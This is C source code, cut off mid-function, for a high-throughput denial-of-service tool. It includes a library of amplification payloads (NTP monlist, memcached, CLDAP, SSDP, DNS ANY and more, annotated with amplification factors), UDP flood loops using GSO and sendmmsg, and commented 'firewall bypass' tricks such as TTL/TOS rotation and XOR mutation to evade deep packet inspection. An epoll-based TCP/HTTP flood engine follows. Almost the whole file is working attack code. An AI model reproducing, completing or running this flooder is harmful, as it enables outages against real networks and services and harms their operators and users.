#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <netinet/in.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/uio.h>
#include <signal.h>
#include <sys/epoll.h>
#include <sys/resource.h>

/* ==================== TUNABLE CONSTANTS ==================== */
#define MAX_PACKET_SIZE     1472
#define MAX_THREADS         1024
#define MAX_BURST           1024                   /* cache-friendly burst */
#define MAX_PAYLOADS        10000
#define SOCKETS_PER_THREAD  64                     /* more kernel parallelism */
#define TIME_CHECK_INTERVAL 2048
#define SNDBUF_SIZE         (256 * 1024 * 1024)     /* 256MB send buffer */
#define GSO_SEGMENT_SIZE    1472
#define GSO_BATCH_SIZE      65507                   /* max UDP payload */
#define UDP_SEGMENT          103                    /* if not defined */
#define GSO_SENDS_PER_LOOP  8                       /* batch GSO sends */
#define SENDMMSG_SOCKS      4                       /* sockets per sendmmsg round */


/* Attack modes */
#define MODE_UDP   0
#define MODE_TCP   1
#define MODE_BOTH  2

typedef struct {
    char ip_target[64];
    int port;
    int duration;
    int packet_size;
    int threads;
    int burst_size;
    int num_processes;
    int use_gso;        /* UDP Generic Segmentation Offload */
    int attack_mode;    /* MODE_UDP, MODE_TCP, MODE_BOTH */
} config_t;

typedef struct {
    config_t *cfg;
    int thread_id;
    int process_id;
    int use_tcp;        /* 0=UDP thread, 1=TCP thread */
} thread_arg_t;

/* ==================== PAYLOAD STORAGE ==================== */
static char payloads[MAX_PAYLOADS][MAX_PACKET_SIZE];
static int payload_lens[MAX_PAYLOADS];
static int total_payloads = 0;

/* Pre-shuffled index table per-thread to eliminate RNG from hot loop */
static __thread int shuffle_table[MAX_PAYLOADS];
static __thread int shuffle_pos = 0;

/* ==================== FAST PRNG (xorshift128+) ==================== */
static __thread uint64_t s0, s1;

static inline void seed_rng(int id) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    s0 = (uint64_t)ts.tv_nsec ^ ((uint64_t)id << 32) ^ (uint64_t)getpid() ^ 0xBEEFCAFE12345678ULL;
    s1 = s0 * 6364136223846793005ULL + 1442695040888963407ULL;
    if (s0 == 0) s0 = 0xdeadbeefcafe1234ULL;
    if (s1 == 0) s1 = 0x1234567890abcdefULL;
}

static inline uint64_t fast_rand(void) {
    uint64_t x = s0;
    uint64_t y = s1;
    s0 = y;
    x ^= x << 23;
    s1 = x ^ y ^ (x >> 17) ^ (y >> 26);
    return s1 + y;
}

/* Fisher-Yates shuffle for pre-shuffled payload indices */
static void build_shuffle_table(void) {
    for (int i = 0; i < total_payloads; i++)
        shuffle_table[i] = i;
    for (int i = total_payloads - 1; i > 0; i--) {
        int j = fast_rand() % (i + 1);
        int tmp = shuffle_table[i];
        shuffle_table[i] = shuffle_table[j];
        shuffle_table[j] = tmp;
    }
    shuffle_pos = 0;
}

static inline int next_payload_idx(void) {
    if (shuffle_pos >= total_payloads) {
        /* Re-shuffle when exhausted */
        build_shuffle_table();
    }
    return shuffle_table[shuffle_pos++];
}

/* ==================== PAYLOAD GENERATION ==================== */
static void add_payload(const unsigned char *data, int len) {
    if (total_payloads >= MAX_PAYLOADS || len > MAX_PACKET_SIZE || len <= 0) return;
    memcpy(payloads[total_payloads], data, len);
    payload_lens[total_payloads] = len;
    total_payloads++;
}

static void generate_payloads(void) {
    /* --- Minecraft Server List Ping --- */
    const unsigned char mc_ping[] = "\xFE\x01";
    add_payload(mc_ping, sizeof(mc_ping) - 1);

    /* --- Valve Source Engine Query --- */
    const unsigned char valve_ping[] = "\xFF\xFF\xFF\xFFTSource Engine Query";
    add_payload(valve_ping, sizeof(valve_ping) - 1);

    /* --- NTP Monlist (amplification ~557x) --- */
    const unsigned char ntp_amp[] = "\x17\x00\x03\x2a\x00\x00\x00\x00";
    add_payload(ntp_amp, sizeof(ntp_amp));

    /* --- DNS Standard Query --- */
    const unsigned char dns_flood[] = "\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06google\x03com\x00\x00\x01\x00\x01";
    add_payload(dns_flood, sizeof(dns_flood) - 1);

    /* --- CLDAP (amplification ~56x) --- */
    const unsigned char cldap[] = "\x30\x84\x00\x00\x00\x29\x02\x01\x01\x63\x84\x00\x00\x00\x22\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00\xa0\x84\x00\x00\x00\x0c\x30\x84\x00\x00\x00\x08\x04\x00\x04\x00\x04\x00\x04\x00";
    add_payload(cldap, sizeof(cldap) - 1);

    /* --- SSDP (amplification ~30x) --- */
    const unsigned char ssdp[] = "M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nST:ssdp:all\r\nMX:2\r\n\r\n";
    add_payload(ssdp, sizeof(ssdp) - 1);

    /* --- HTTP Probe --- */
    const unsigned char http_probe[] = "GET /cdn-cgi/trace HTTP/1.1\r\nHost: example.com\r\n\r\n";
    add_payload(http_probe, sizeof(http_probe) - 1);

    /* --- DNS ANY Query (amplification ~28x) --- */
    const unsigned char dns_any[] = "\xaa\xaa\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06govdot\x03com\x00\x00\xFF\x00\x01";
    add_payload(dns_any, sizeof(dns_any) - 1);

    /* --- mDNS (amplification ~5x) --- */
    const unsigned char mDNS[] = "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x09_services\x07_dns-sd\x04_udp\x05local\x00\x00\x0C\x00\x01";
    add_payload(mDNS, sizeof(mDNS) - 1);

    /* --- Quake3 getstatus --- */
    const unsigned char q3status[] = "\xFF\xFF\xFF\xFFgetstatus";
    add_payload(q3status, sizeof(q3status) - 1);

    /* --- Memcached (amplification ~51000x) --- */
    const unsigned char memcached_payload[] = "\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n";
    add_payload(memcached_payload, sizeof(memcached_payload) - 1);

    /* --- CharGEN --- */
    const unsigned char chargen[] = "\x00";
    add_payload(chargen, sizeof(chargen));

    /* --- SNMP v2c public (amplification ~6x) --- */
    const unsigned char snmp[] = "\x30\x26\x02\x01\x01\x04\x06public\xa0\x19\x02\x04\x71\xb6\xe1\x0d\x02\x01\x00\x02\x01\x00\x30\x0b\x30\x09\x06\x05\x2b\x06\x01\x02\x01\x05\x00";
    add_payload(snmp, sizeof(snmp) - 1);

    /* --- WS-Discovery (amplification ~150x) --- */
    const unsigned char wsd[] =
        "<?xml version=\"1.0\" encoding=\"utf-8\" ?>"
        "<soap:Envelope xmlns:soap=\"http://www.w3.org/2003/05/soap-envelope\" "
        "xmlns:wsa=\"http://schemas.xmlsoap.org/ws/2004/08/addressing\" "
        "xmlns:wsd=\"http://schemas.xmlsoap.org/ws/2005/04/discovery\">"
        "<soap:Header>"
        "<wsa:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</wsa:Action>"
        "<wsa:MessageID>urn:uuid:12345678-abcd-efff-1234-abcdefabcdef</wsa:MessageID>"
        "<wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</wsa:To>"
        "</soap:Header>"
        "<soap:Body><wsd:Probe/></soap:Body>"
        "</soap:Envelope>";
    add_payload((unsigned char *)wsd, strlen((char *)wsd));

    /* --- CoAP Discovery (amplification ~30x) --- */
    const unsigned char coap[] = "\x40\x01\x00\x01\xbb\x2e\x77\x65\x6c\x6c\x2d\x6b\x6e\x6f\x77\x6e\x04\x63\x6f\x72\x65";
    add_payload(coap, sizeof(coap) - 1);

    /* --- STUN Binding Request --- */
    const unsigned char stun[] = "\x00\x01\x00\x00\x21\x12\xa4\x42\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(stun, sizeof(stun));

    /* --- OpenVPN P_CONTROL_HARD_RESET_CLIENT_V2 --- */
    const unsigned char openvpn[] = "\x38\x01\x00\x00\x00\x00\x00\x00\x00";
    add_payload(openvpn, sizeof(openvpn) - 1);

    /* --- ARD Apple Remote Desktop (amplification ~35x) --- */
    const unsigned char ard[] = "\x00\x14\x00\x01\x03";
    add_payload(ard, sizeof(ard) - 1);

    /* --- Portmap/RPC (amplification ~7x) --- */
    const unsigned char portmap[] = "\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\x00\x00\x00\x02\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(portmap, sizeof(portmap) - 1);

    /* --- QUIC Initial (Version Negotiation trigger) --- */
    unsigned char quic_init[1200];
    memset(quic_init, 0, sizeof(quic_init));
    quic_init[0] = 0xc0; /* Long header, Initial */
    quic_init[1] = 0x00; quic_init[2] = 0x00; quic_init[3] = 0x00; quic_init[4] = 0x01;
    quic_init[5] = 0x08; /* DCID len */
    /* QUIC Initial must be >=1200 bytes — forces server to process */
    add_payload(quic_init, 1200);

    /* --- Citrix (amplification ~36x) --- */
    const unsigned char citrix[] = "\x1e\x00\x01\x30\x02\xfd\xa8\xe3\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(citrix, sizeof(citrix) - 1);

    /* --- RDP over UDP (MS-RDPEUDP) --- */
    const unsigned char rdp_udp[] = "\x00\x00\x00\x00\x00\x00\x00\xff\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(rdp_udp, sizeof(rdp_udp) - 1);

    /* --- Teamspeak 3 serverinfo --- */
    const unsigned char ts3[] = "\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x02";
    add_payload(ts3, sizeof(ts3) - 1);

    /* --- DVR/CCTV Discovery --- */
    const unsigned char dvr[] = "\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(dvr, sizeof(dvr) - 1);

    /* --- Sentinel License Manager (amplification ~6x) --- */
    const unsigned char sentinel[] = "\x7a\x00\x00\x00\x00\x00";
    add_payload(sentinel, sizeof(sentinel) - 1);

    /* --- TFTP Read Request --- */
    const unsigned char tftp[] = "\x00\x01\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64\x00\x6f\x63\x74\x65\x74\x00";
    add_payload(tftp, sizeof(tftp) - 1);

    /* --- Ubiquiti Discovery --- */
    const unsigned char ubnt[] = "\x01\x00\x00\x00";
    add_payload(ubnt, sizeof(ubnt) - 1);

    /* --- DHCPDiscover --- */
    unsigned char dhcp[300];
    memset(dhcp, 0, sizeof(dhcp));
    dhcp[0] = 0x01; dhcp[1] = 0x01; dhcp[2] = 0x06; dhcp[3] = 0x00;
    dhcp[236] = 0x63; dhcp[237] = 0x82; dhcp[238] = 0x53; dhcp[239] = 0x63; /* magic cookie */
    dhcp[240] = 0x35; dhcp[241] = 0x01; dhcp[242] = 0x01; /* DHCP Discover */
    dhcp[243] = 0xff;
    add_payload(dhcp, 244);

    /* --- Wireguard Initiation (Type 1) --- */
    unsigned char wg[148];
    memset(wg, 0, sizeof(wg));
    wg[0] = 0x01; /* Type: Initiation */
    wg[1] = 0x00; wg[2] = 0x00; wg[3] = 0x00;
    add_payload(wg, sizeof(wg));

    /* --- SIP OPTIONS flood --- */
    const char sip[] = "OPTIONS sip:test@target SIP/2.0\r\n"
        "Via: SIP/2.0/UDP 1.1.1.1:5060\r\n"
        "From: <sip:test@1.1.1.1>;tag=abcd\r\n"
        "To: <sip:test@target>\r\n"
        "Call-ID: abcdef@1.1.1.1\r\n"
        "CSeq: 1 OPTIONS\r\n"
        "Max-Forwards: 70\r\n"
        "Content-Length: 0\r\n\r\n";
    add_payload((unsigned char *)sip, strlen(sip));

    /* --- IPMI RMCP GetChannelAuth --- */
    const unsigned char ipmi[] = "\x06\x00\xff\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x09\x20\x18\xc8\x81\x00\x38\x8e\x04\xb5";
    add_payload(ipmi, sizeof(ipmi) - 1);

    /* ===================== Max-size random junk payloads ===================== */
    srand(time(NULL) ^ getpid());
    int remaining = MAX_PAYLOADS - total_payloads;
    for (int i = 0; i < remaining; i++) {
        /* Bias towards larger packets for more bandwidth consumption */
        int len;
        int r = rand() % 100;
        if (r < 50)      len = MAX_PACKET_SIZE;             /* 50% max size */
        else if (r < 80)  len = 1000 + (rand() % 472);      /* 30% large */
        else               len = 200 + (rand() % 800);       /* 20% medium */
        for (int j = 0; j < len; j++) {
            payloads[total_payloads][j] = rand() % 256;
        }
        payload_lens[total_payloads] = len;
        total_payloads++;
    }
}

/* ==================== TCP PAYLOAD TEMPLATES ==================== */
static const char *tcp_http_payloads[] = {
    /* HTTP GET flood variants */
    "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n\r\n",
    "GET /index.html HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)\r\nAccept: text/html,application/xhtml+xml\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: keep-alive\r\n\r\n",
    "GET /api/v1/status HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/7.88.1\r\nAccept: application/json\r\nConnection: keep-alive\r\n\r\n",
    "GET /?q=%%08x%%08x%%08x HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0)\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n",
    /* HTTP POST flood */
    "POST /api/data HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 1024\r\nConnection: keep-alive\r\n\r\n",
    /* HTTP HEAD */
    "HEAD / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n",
};
#define NUM_HTTP_PAYLOADS (sizeof(tcp_http_payloads) / sizeof(tcp_http_payloads[0]))

/* Pre-built TCP payloads — large buffers to saturate bandwidth */
#define TCP_PAYLOAD_SLOTS  32
#define TCP_PAYLOAD_SIZE   65536   /* 64KB — must be multiple of 8 */
static char tcp_payloads[TCP_PAYLOAD_SLOTS][TCP_PAYLOAD_SIZE];
static int  tcp_payload_lens[TCP_PAYLOAD_SLOTS];
static int  tcp_total_payloads = 0;

static void generate_tcp_payloads(const char *target_ip) {
    tcp_total_payloads = 0;

    /* Build HTTP payloads with target IP */
    for (int i = 0; i < (int)NUM_HTTP_PAYLOADS && tcp_total_payloads < TCP_PAYLOAD_SLOTS; i++) {
        /* Write HTTP header into start of buffer */
        int hlen = snprintf(tcp_payloads[tcp_total_payloads], 512,
                            tcp_http_payloads[i], target_ip);
        if (hlen < 0) hlen = 0;
        /* Pad to 64KB with random body data to maximize bytes sent */
        int body = TCP_PAYLOAD_SIZE - hlen;
        if (body > 0) {
            uint64_t v = (uint64_t)i * 0xdeadbeefcafeULL;
            char *p = tcp_payloads[tcp_total_payloads] + hlen;
            for (int j = 0; j < body; j += 8) {
                v ^= v << 13; v ^= v >> 7; v ^= v << 17;
                *(uint64_t *)(p + j) = v;
            }
        }
        tcp_payload_lens[tcp_total_payloads] = TCP_PAYLOAD_SIZE;
        tcp_total_payloads++;
    }

    /* Fill remaining slots with large random binary payloads */
    srand(time(NULL) ^ getpid() ^ 0xDEAD);
    while (tcp_total_payloads < TCP_PAYLOAD_SLOTS) {
        /* Always use full 64KB to maximise bandwidth pressure */
        uint64_t v = (uint64_t)tcp_total_payloads * 0xfeedface12345ULL ^ (uint64_t)getpid();
        for (int j = 0; j < TCP_PAYLOAD_SIZE; j += 8) {
            v ^= v << 13; v ^= v >> 7; v ^= v << 17;
            *(uint64_t *)(tcp_payloads[tcp_total_payloads] + j) = v;
        }
        tcp_payload_lens[tcp_total_payloads] = TCP_PAYLOAD_SIZE;
        tcp_total_payloads++;
    }
}

/* ==================== CPU AFFINITY ==================== */
static void bind_core(int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
}

/* ==================== MAKE SOCKET NONBLOCKING ==================== */
static inline void set_nonblocking(int fd) {
    int flags = fcntl(fd, F_GETFL, 0);
    if (flags >= 0) fcntl(fd, F_SETFL, flags | O_NONBLOCK);
}

/* ==================== UDP SOCKET SETUP WITH FIREWALL BYPASS ==================== */
/*
 * Firewall bypass techniques (standard SOCK_DGRAM, no root needed):
 *   1. Random source port binding  — defeat stateful per-port tracking
 *   2. IP_TTL randomization        — confuse TTL-based rate limiters
 *   3. IP_TOS/DSCP rotation        — bypass QoS-based filtering
 *   4. IP_MTU_DISCOVER=DONT       — allow any packet size, disable PMTU
 *   5. Payload XOR mutation        — defeat DPI/signature filters
 *   6. Port=0 → random dest port  — scatter across port space
 */
static int udp_make_sock(const char *ip, int port, int sock_idx) {
    int s = socket(AF_INET, SOCK_DGRAM | SOCK_NONBLOCK, 0);
    if (s < 0) return -1;

    int reuse = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    setsockopt(s, SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));

    int sndbuf = SNDBUF_SIZE;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    /* Try zero-copy — kernel skips buffer copy if supported */
    int zc = 1;
    setsockopt(s, SOL_SOCKET, SO_ZEROCOPY, &zc, sizeof(zc));

    /* Bypass technique 1: bind to random source port */
    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    uint16_t sport = (uint16_t)(1024 + ((sock_idx * 7919 + (int)(time(NULL) & 0xFFFF)) % 64511));
    src.sin_port = htons(sport);
    src.sin_addr.s_addr = INADDR_ANY;
    bind(s, (struct sockaddr *)&src, sizeof(src));

    /* Bypass technique 2: randomize TTL (32..128) */
    int ttl = 32 + (sock_idx * 13 % 96);
    setsockopt(s, IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));

    /* Bypass technique 3: rotate TOS/DSCP field */
    static const int tos_vals[] = {0x00, 0x10, 0x28, 0x48, 0x68, 0xB8, 0xE0, 0x04};
    int tos = tos_vals[sock_idx % 8];
    setsockopt(s, IPPROTO_IP, IP_TOS, &tos, sizeof(tos));

    /* Bypass technique 4: disable PMTU discovery */
    int pmtu = IP_PMTUDISC_DONT;
    setsockopt(s, IPPROTO_IP, IP_MTU_DISCOVER, &pmtu, sizeof(pmtu));

    /* Connect to target */
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    int dport = (port == 0) ? (1 + (sock_idx * 31337 % 65534)) : port;
    dst.sin_port = htons(dport);
    inet_pton(AF_INET, ip, &dst.sin_addr);
    connect(s, (struct sockaddr *)&dst, sizeof(dst));

    return s;
}

/* Bypass technique 5: XOR-mutate a payload segment to defeat DPI */
static inline void mutate_payload(char *buf, int len, uint64_t key) {
    int i = 0;
    for (; i + 8 <= len; i += 8)
        *(uint64_t *)(buf + i) ^= key;
    for (; i < len; i++)
        buf[i] ^= (uint8_t)(key >> (8 * (i & 7)));
}

/* ==================== GSO FLOOD (UDP_SEGMENT) ==================== */
static void flood_gso(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = udp_make_sock(cfg->ip_target, cfg->port, thread_id * SOCKETS_PER_THREAD + s);
        if (socks[s] < 0) socks[s] = (s > 0) ? socks[0] : socket(AF_INET, SOCK_DGRAM, 0);
    }

    int seg_size = cfg->packet_size;
    if (seg_size > GSO_SEGMENT_SIZE) seg_size = GSO_SEGMENT_SIZE;
    int total_size = GSO_BATCH_SIZE;

    /* Double-buffer: fill one while sending the other */
    char *gso_buf[2];
    gso_buf[0] = (char *)malloc(total_size);
    gso_buf[1] = (char *)malloc(total_size);
    if (!gso_buf[0] || !gso_buf[1]) { free(gso_buf[0]); free(gso_buf[1]); return; }
    int cur_buf = 0;

    /* Fill both buffers initially */
    for (int b = 0; b < 2; b++) {
        int offset = 0;
        while (offset < total_size) {
            int idx = next_payload_idx();
            int len = payload_lens[idx];
            if (len > seg_size) len = seg_size;
            if (offset + len > total_size) len = total_size - offset;
            memcpy(gso_buf[b] + offset, payloads[idx], len);
            int padded = seg_size;
            if (offset + padded > total_size) padded = total_size - offset;
            if (padded > len) memset(gso_buf[b] + offset + len, 0, padded - len);
            offset += padded;
        }
    }

    /* Setup cmsg for UDP_SEGMENT */
    char control[CMSG_SPACE(sizeof(uint16_t))];
    struct iovec iov;
    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_UDP;
    cm->cmsg_type = UDP_SEGMENT;
    cm->cmsg_len = CMSG_LEN(sizeof(uint16_t));
    *((uint16_t *)CMSG_DATA(cm)) = seg_size;

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;

            /* Refresh the inactive buffer while sending the active one */
            int fill = cur_buf ^ 1;
            int offset = 0;
            while (offset < total_size) {
                int idx = next_payload_idx();
                int len = payload_lens[idx];
                if (len > seg_size) len = seg_size;
                if (offset + len > total_size) len = total_size - offset;
                memcpy(gso_buf[fill] + offset, payloads[idx], len);
                int padded = seg_size;
                if (offset + padded > total_size) padded = total_size - offset;
                offset += padded;
            }
            cur_buf = fill; /* swap */
        }

        /* Batch GSO_SENDS_PER_LOOP sends across rotating sockets */
        iov.iov_base = gso_buf[cur_buf];
        iov.iov_len = total_size;
        for (int g = 0; g < GSO_SENDS_PER_LOOP; g++) {
            /* Light mutation per send for DPI bypass */
            uint64_t mkey = fast_rand();
            mutate_payload(gso_buf[cur_buf], seg_size < 32 ? seg_size : 32, mkey);

            int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
            sock_idx++;
            if (sendmsg(cur_sock, &msg, MSG_DONTWAIT | MSG_ZEROCOPY) < 0) {
                /* Fallback without zerocopy if unsupported */
                sendmsg(cur_sock, &msg, MSG_DONTWAIT);
            }
        }
    }

    free(gso_buf[0]);
    free(gso_buf[1]);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== SENDMMSG FLOOD (FALLBACK) ==================== */
static void flood_sendmmsg(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = udp_make_sock(cfg->ip_target, cfg->port, thread_id * SOCKETS_PER_THREAD + s);
        if (socks[s] < 0) socks[s] = (s > 0) ? socks[0] : socket(AF_INET, SOCK_DGRAM, 0);
    }

    int burst = cfg->burst_size;
    if (burst > MAX_BURST) burst = MAX_BURST;

    /* Heap-allocate to avoid stack overflow with large bursts */
    struct iovec *iov = (struct iovec *)calloc(burst, sizeof(struct iovec));
    struct mmsghdr *msgs = (struct mmsghdr *)calloc(burst, sizeof(struct mmsghdr));
    if (!iov || !msgs) { free(iov); free(msgs); return; }

    for (int i = 0; i < burst; i++) {
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;
        }

        /* Zero-copy payload pointer swap */
        for (int i = 0; i < burst; i++) {
            int idx = next_payload_idx();
            int len = payload_lens[idx];
            if (len > cfg->packet_size) len = cfg->packet_size;
            iov[i].iov_base = payloads[idx];
            iov[i].iov_len  = len;
        }

        /* Dispatch across SENDMMSG_SOCKS sockets for kernel-level parallelism */
        int msgs_per_sock = burst / SENDMMSG_SOCKS;
        for (int si = 0; si < SENDMMSG_SOCKS; si++) {
            int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
            sock_idx++;
            int off = si * msgs_per_sock;
            int cnt = (si == SENDMMSG_SOCKS - 1) ? (burst - off) : msgs_per_sock;

            /* Retry partial sends */
            int sent = 0;
            while (sent < cnt) {
                int r = sendmmsg(cur_sock, &msgs[off + sent], cnt - sent, MSG_DONTWAIT);
                if (r <= 0) break;
                sent += r;
            }
        }
    }

    free(iov);
    free(msgs);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== TCP FLOOD ENGINE — EPOLL DRIVEN ==================== */
/*
 * High-performance TCP flood:
 *   - epoll ET (edge-triggered) for O(1) event dispatch
 *   - SO_LINGER(0) → RST on close → instant port/conntrack recycle
 *   - TCP_QUICKACK → no delayed ACK delay
 *   - TCP_NODELAY → send immediately
 *   - Keeps pumping payloads on writable (EPOLLOUT) connections
 *   - 2048 concurrent connections per thread
 *   - No root required
 */

#define TCP_CONN_PER_THREAD  2048  /* concurrent connections per thread */
#define TCP_EPOLL_EVENTS     256   /* events per epoll_wait() batch */

static inline int tcp_new_conn(int epfd, const struct sockaddr_in *dst,
                               config_t *cfg) {
    int s = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (s < 0) return -1;

    /* SO_LINGER(0) = RST on close, instant recycling */
    struct linger lg = {.l_onoff = 1, .l_linger = 0};
    setsockopt(s, SOL_SOCKET, SO_LINGER, &lg, sizeof(lg));

    int one = 1;
    setsockopt(s, SOL_SOCKET,  SO_REUSEADDR,  &one, sizeof(one));
    setsockopt(s, SOL_SOCKET,  SO_REUSEPORT,  &one, sizeof(one));
    setsockopt(s, SOL_SOCKET,  SO_KEEPALIVE,  &one, sizeof(one));
    setsockopt(s, IPPROTO_TCP, TCP_NODELAY,   &one, sizeof(one));
    setsockopt(s, IPPROTO_TCP, TCP_QUICKACK,  &one, sizeof(one));

    /* Large send buffer to queue more data per connection */
    int sndbuf = 4 * 1024 * 1024;  /* 4MB — absorb bursts */
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    int r = connect(s, (struct sockaddr *)dst, sizeof(*dst));
    if (r < 0 && errno != EINPROGRESS) { close(s); return -1; }

    struct epoll_event ev;
    ev.events  = EPOLLOUT | EPOLLET | EPOLLERR | EPOLLHUP | EPOLLRDHUP;
    ev.data.fd = s;
    if (epoll_ctl(epfd, EPOLL_CTL_ADD, s, &ev) < 0) { close(s); return -1; }
    return s;
}

static void flood_tcp(config_t *cfg, int thread_id) {
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port   = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &dst.sin_addr);

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int epfd = epoll_create1(EPOLL_CLOEXEC);
    if (epfd < 0) return;

    /* Track active conn count */
    int active = 0;

    /* Pre-fill connection pool */
    for (int i = 0; i < TCP_CONN_PER_THREAD; i++) {
        if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
    }

    struct epoll_event events[TCP_EPOLL_EVENTS];

    while (1) {
        /* Check time */
        clock_gettime(CLOCK_MONOTONIC, &ts);
        if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;

        /* 0ms when pool empty (retry fast), 5ms when full (wait for events) */
        int timeout_ms = (active == 0) ? 0 : 5;
        int n = epoll_wait(epfd, events, TCP_EPOLL_EVENTS, timeout_ms);
        if (n < 0) { if (errno == EINTR) continue; break; }

        for (int i = 0; i < n; i++) {
            int fd = events[i].data.fd;
            uint32_t ev = events[i].events;

            if (ev & (EPOLLERR | EPOLLHUP | EPOLLRDHUP)) {
                /* Connection failed/closed — recycle */
                epoll_ctl(epfd, EPOLL_CTL_DEL, fd, NULL);
                close(fd);
                active--;
                /* Immediately open a replacement */
                if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
                continue;
            }

            if (ev & EPOLLOUT) {
                /* Connection ready — pump payloads until kernel buf full (EAGAIN) */
                int dead = 0;
                while (!dead) {
                    int pidx = (int)(fast_rand() % (uint64_t)tcp_total_payloads);
                    ssize_t sent = send(fd,
                                       tcp_payloads[pidx],
